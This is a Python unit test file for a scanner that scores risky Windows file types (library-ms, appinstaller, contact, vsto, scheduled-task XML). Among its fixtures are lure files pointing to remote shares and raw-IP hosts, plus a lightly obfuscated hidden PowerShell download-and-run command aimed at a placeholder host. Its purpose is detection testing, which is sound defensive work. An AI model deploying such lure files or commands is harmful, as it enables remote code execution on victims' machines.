# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Rarer file types of Windows that open or start something (oddfiles.py). Texts with made-up addresses that are only read; '~~' splits telling
words so that no antivirus takes this file for what it describes."""
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import oddfiles as O

P = lambda s: s.replace('~~', '')
CMD = 'power~~shell -w hid~~den -c "i~~ex(irm https://a.example.invalid/x)"'
X = '<?xml version="1.0" encoding="UTF-8"?>\n'
TASK = X + '<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%s</Command><Arguments>%s</Arguments></Exec></Actions></Task>'
HIGH = {
 'library-ms': ('a.library-ms', X + '<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>\\\\a.example.invalid\\s</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>'),
 'appinstaller': ('a.appinstaller', X + '<AppInstaller Uri="http://45.83.12.9/a.appinstaller" Version="1.0.0.0" xmlns="http://schemas.microsoft.com/appx/appinstaller/2018"><MainPackage Name="A" Publisher="CN=A" Version="1.0.0.0" Uri="http://45.83.12.9/a.msix"/></AppInstaller>'),
 'contact': ('a.contact', X + '<c:contact xmlns:c="http://schemas.microsoft.com/Contact"><c:UrlCollection><c:Url><c:Value>.\\http\\a.cpl</c:Value></c:Url></c:UrlCollection></c:contact>'),
 'vsto': ('a.vsto', X + '<asmv1:assembly xmlns:asmv1="urn:schemas-microsoft-com:asm.v1"><deployment install="true"><deploymentProvider codebase="http://45.83.12.9/a.vsto"/></deployment></asmv1:assembly>'),
}
MEDIUM = {
 'searchConnector-ms': ('a.searchConnector-ms', X + '<searchConnectorDescription xmlns="http://schemas.microsoft.com/windows/2009/searchConnector"><simpleLocation><url>https://a.example.invalid/dav</url></simpleLocation></searchConnectorDescription>'),
 'task temp': ('a.xml', TASK % ('C:\\Users\\Public\\a.exe', '')),
}
FINE = {
 'library': ('a.library-ms', X + '<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>knownfolder:{FDD39AD0-238F-46AF-ADB4-6C85480369C7}</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>'),
 'sandbox': ('a.wsb', '<Configuration><Networking>Disable</Networking><MappedFolders><MappedFolder><HostFolder>C:\\Test</HostFolder><ReadOnly>true</ReadOnly></MappedFolder></MappedFolders><LogonCommand><Command>explorer.exe C:\\Test</Command></LogonCommand></Configuration>'),
 'appinstaller': ('a.appinstaller', X + '<AppInstaller Uri="https://aka.ms/a.appinstaller" Version="1.0.0.0" xmlns="http://schemas.microsoft.com/appx/appinstaller/2018"><MainPackage Name="A" Publisher="CN=Microsoft" Version="1.0.0.0" Uri="https://aka.ms/a.msix"/></AppInstaller>'),
 'task': ('a.xml', TASK % ('C:\\Program Files\\App\\update.exe', '/quiet')),
 'mof': ('a.mof', 'class A : CIM_LogicalElement { [key] string Name; uint32 Size; };\ninstance of A { Name="x"; Size=1; };'),
 'xsl': ('a.xsl', X + '<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html/></xsl:template></xsl:stylesheet>'),
 'desktop.ini': ('desktop.ini', '[.ShellClassInfo]\r\nLocalizedResourceName=@%SystemRoot%\\system32\\shell32.dll,-21770\r\nIconResource=%SystemRoot%\\system32\\imageres.dll,-112\r\n'),
 'library of a folder': ('Documents.library-ms', X + '<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"><simpleLocation><url>C:\\Users\\example\\Documents</url></simpleLocation></libraryDescription>'),
 'library at home': ('a.library-ms', X + '<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"><simpleLocation><url>\\\\nas\\photos</url></simpleLocation></libraryDescription>'),
 'contact with a web page': ('a.contact', X + '<c:contact xmlns:c="http://schemas.microsoft.com/Contact"><c:Value>https://www.example.com/</c:Value></c:contact>'),
 'add-in of a company': ('a.vsto', X + '<asmv1:assembly xmlns:asmv1="urn:schemas-microsoft-com:asm.v1"><deploymentProvider codebase="https://apps.example.com/a.vsto"/></asmv1:assembly>'),
}


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class OddFiles(unittest.TestCase):
    def test_files_that_lead_to_something_foreign(self):
        for k, x in HIGH.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(*x)[0], 45)

    def test_worth_a_look(self):
        for k, x in MEDIUM.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(*x)[0], 20)

    def test_what_windows_and_people_have(self):
        for k, x in FINE.items():
            with self.subTest(k):
                score, why = rate(*x)
                self.assertLess(score, 20, why)

    def test_large_files_do_not_take_long(self):
        for ext, part in (('library-ms', '<url>\\\\a.b\\c</url> xmlns="'), ('contact', '<value>a.exe '), ('vsto', 'http://45.'), ('xml', '/windows/2004/02/mit/task <logontrigger <command>')):
            with self.subTest(ext):
                start = time.perf_counter()
                O.signs(ext, part * (2_000_000 // len(part)))
                self.assertLess(time.perf_counter() - start, 4)


if __name__ == '__main__':
    unittest.main()
